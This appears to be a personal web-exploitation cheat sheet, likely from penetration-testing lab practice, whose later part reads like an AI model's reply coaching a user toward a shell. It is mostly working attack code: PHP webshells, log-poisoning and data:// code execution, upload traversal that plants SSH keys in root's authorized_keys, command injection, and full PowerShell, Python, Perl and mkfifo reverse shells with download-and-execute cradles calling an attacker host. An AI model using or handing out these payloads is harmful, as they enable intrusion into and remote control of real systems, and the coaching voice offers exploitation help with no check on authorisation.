
# 🛡️ Web Exploitation Notes: LFI, RFI, Uploads, PHP Wrappers, PowerShell RCE

---

## 📁 Directory Traversal (LFI)

### ✅ Syntax

```text
../../../../../etc/passwd
```

### ✅ Example

```http
GET /index.php?page=../../../../etc/passwd
```

### 🔚 Bypass Techniques (Ending Special Characters)

- `%2e` – URL-encoded `.`
    
- `%20` – space (can bypass some filters)
    
- `%00` – null byte (legacy)
    
- `/` – standard separator
    
- `..%2f..%2f..` – double-encoded slashes
    

---

## 📦 File Inclusion Vulnerabilities

### ✅ Access Log Injection + RCE

1. Web server logs **User-Agent** headers to `access.log`
    
2. Inject PHP code in **User-Agent**:
    
    ```
    User-Agent: <?php system($_GET['cmd']); ?>
    ```
    
3. Then include it:
    
    ```
    /index.php?page=../../../../var/log/apache2/access.log&cmd=whoami
    ```
    

---

## 🔄 PHP Wrappers

### 🔹 Base64 Source Code Disclosure

```php
php://filter/convert.base64-encode/resource=admin.php
```

- Outputs base64-encoded source of `admin.php`
    
- May reveal hardcoded credentials (e.g., SSH keys)
    

### 🔹 `data://` Wrapper (Code Execution)

```bash
curl "http://target/page=data://text/plain,<?php%20system('id');?>"
```

> Executes inline PHP code via `data:` stream

---

## 🕳️ Simple Backdoor for RFI

### File: `simple-backdoor.php`

```php
<?php echo system($_GET['cmd']); ?>
```

### Usage:

```bash
curl http://target/uploads/simple-backdoor.pHP?cmd=whoami
```

Or for PowerShell reverse shell:

```bash
curl http://target/uploads/simple-backdoor.pHP?cmd=powershell -enc <Base64>
```

---

## ⬆️ File Upload Exploits

### 1. Find Upload Feature

### 2. Bypass Path Restriction with Traversal

```http
filename=../../../../../root/.ssh/authorized_keys
```

> Used to drop SSH key into root (if web server runs as root — rare)

---

### ✅ SSH Key Injection Steps

```bash
ssh-keygen -t rsa
cat id_rsa.pub > authorized_keys
```

Upload using crafted POST:

```http
POST /upload
filename=../../../../../root/.ssh/authorized_keys
```

---

## 💥 Command Injection via POST

### Example Target:

```bash
curl -X POST --data 'Archive=git' http://192.168.50.189:8000/archive
```

### Exploit with Injection:

```bash
curl -X POST --data 'Archive=git;ipconfig' http://192.168.50.189:8000/archive
```

Or:

```bash
curl -X POST --data 'Archive=git%3Bipconfig' ...
```

---

## 🪟 PowerShell Reverse Shell (Encoded)

### Base64-encoded PowerShell Payload:

```powershell
$client = New-Object System.Net.Sockets.TCPClient("192.168.119.3",4444);
$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};
while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){
  $data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);
  $sendback = (iex $data 2>&1 | Out-String );
  $sendback2 = $sendback + "PS " + (pwd).Path + "> ";
  $sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);
  $stream.Write($sendbyte,0,$sendbyte.Length);
  $stream.Flush()
};$client.Close()
```

#### Encoding:

```powershell
$EncodedText = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($Text))
```

---

## 📡 PowerCat RCE

### Host `powercat.ps1`:

```bash
cp /usr/share/powershell-empire/empire/server/data/module_source/management/powercat.ps1 .
python3 -m http.server 80
```

### Command:

```powershell
IEX (New-Object System.Net.Webclient).DownloadString("http://192.168.119.3/powercat.ps1");
powercat -c 192.168.119.3 -p 4444 -e powershell
```

### Final Exploit via POST:

```bash
curl -X POST --data 'Archive=git;IEX (New-Object System.Net.Webclient).DownloadString("http://192.168.119.3/powercat.ps1");powercat -c 192.168.119.3 -p 4444 -e powershell' http://target:8000/archive
```

---

## 🧪 Shell Setup

### On Attacker:

```bash
nc -nvlp 4444
```

### Optional:

```bash
python3 -m http.server 80
```

---

## 🔬 Detection & Confirmation

- Upload harmless test files (e.g., `/tmp/probe.txt`) to test path traversal
    
- Use `phpinfo()` in uploaded shell to find real paths
    
- If output is shown, you likely have RCE
    


aspx. 
---

### 🎯 Next Steps: Gain Full Reverse Shell Access

Now that RCE is working, let’s upgrade this to an interactive reverse shell. Here's the cleanest way forward:

---

## 🔁 Method 1: PowerShell Reverse Shell (Best Option)

### 🛠 Step 1: Start a Netcat listener on Kali

```bash
nc -lvnp 4444
```

---

### 🛠 Step 2: Create the PowerShell reverse shell payload

Create a file `shell.ps1`:

```powershell
$client = New-Object System.Net.Sockets.TCPClient("192.168.45.175",4444);
$stream = $client.GetStream();
[byte[]]$bytes = 0..65535|%{0};
while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){
 $data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);
 $sendback = (iex $data 2>&1 | Out-String );
 $sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';
 $sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);
 $stream.Write($sendbyte,0,$sendbyte.Length);
 $stream.Flush()
}
```

---

### 🛠 Step 3: Serve the shell via HTTP

```bash
sudo python3 -m http.server 80
```

---

### 🛠 Step 4: Trigger the payload via your webshell

Encode this for the URL:

```powershell
powershell -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('http://192.168.45.175/shell.ps1')"
```

Use the `cmd.aspx` like this:

```bash
curl "http://192.168.124.192/cmd.aspx?cmd=powershell+-nop+-w+hidden+-c+IEX(New-Object+Net.WebClient).DownloadString('http://192.168.45.175/shell.ps1')"
```

If you're using a browser:

```
http://192.168.124.192/cmd.aspx?cmd=powershell+-nop+-w+hidden+-c+IEX(New-Object+Net.WebClient).DownloadString('http://192.168.45.175/shell.ps1')
```

> 🧠 If it fails, try hosting `shell.ps1` on port 8000 and use `http://192.168.45.175:8000/shell.ps1`.

---

## 🩹 Alternate: Inline PowerShell One-Liner (No Hosting)

Try this directly in the URL:

```bash
curl "http://192.168.124.192/cmd.aspx?cmd=powershell+-nop+-w+hidden+-c+\$client=New-Object+System.Net.Sockets.TCPClient('192.168.45.175',4444);+\$stream=\$client.GetStream();[byte[]]\$bytes=0..65535|%{0};while((\$i=\$stream.Read(\$bytes,0,\$bytes.Length)) -ne 0){;\$data=(New-Object -TypeName System.Text.ASCIIEncoding).GetString(\$bytes,0,\$i);\$sendback=(iex \$data 2>&1 | Out-String );\$sendback2=\$sendback+'PS '+(pwd).Path+'> ';\$sendbyte=([text.encoding]::ASCII).GetBytes(\$sendback2);\$stream.Write(\$sendbyte,0,\$sendbyte.Length);\$stream.Flush()}"
```

---


## ✅ Option 1: Python Reverse Shell (Best for `sudo` user shells)

```bash
curl -X POST http://192.168.124.16/login \
  -d 'username=abc&password=def&ffa=";python3 -c '\''import socket,subprocess,os;s=socket.socket();s.connect(("192.168.45.175",443));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);subprocess.call(["/bin/bash"])'\'';#"'
```

Then start a listener:

```bash
nc -lvnp 443
```

---

### 🛠 Option 2: Perl Reverse Shell (if Python is missing)

```bash
curl -X POST http://192.168.124.16/login \
  -d 'username=abc&password=def&ffa=";perl -e '\''use Socket;$i="192.168.45.175";$p=443;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/bash -i");}'\'';#"'
```

---

### ⚠️ If netcat doesn't support `-e`:

Try the **mkfifo trick**:

```bash
curl -X POST http://192.168.124.16/login \
  -d 'username=abc&password=def&ffa=";mkfifo /tmp/s; /bin/sh </tmp/s | nc 192.168.45.175 443 >/tmp/s;#"'
```

Then:

```bash
nc -lvnp 443
```

---

### 🔐 Tip: Privilege Escalation

Once you land a shell, try:

```bash
sudo -l
```

You might get root if `yelnats` has loose sudo permissions.

---

Let me know which one lands you a shell — and I can walk you through privilege escalation or post-exploitation next.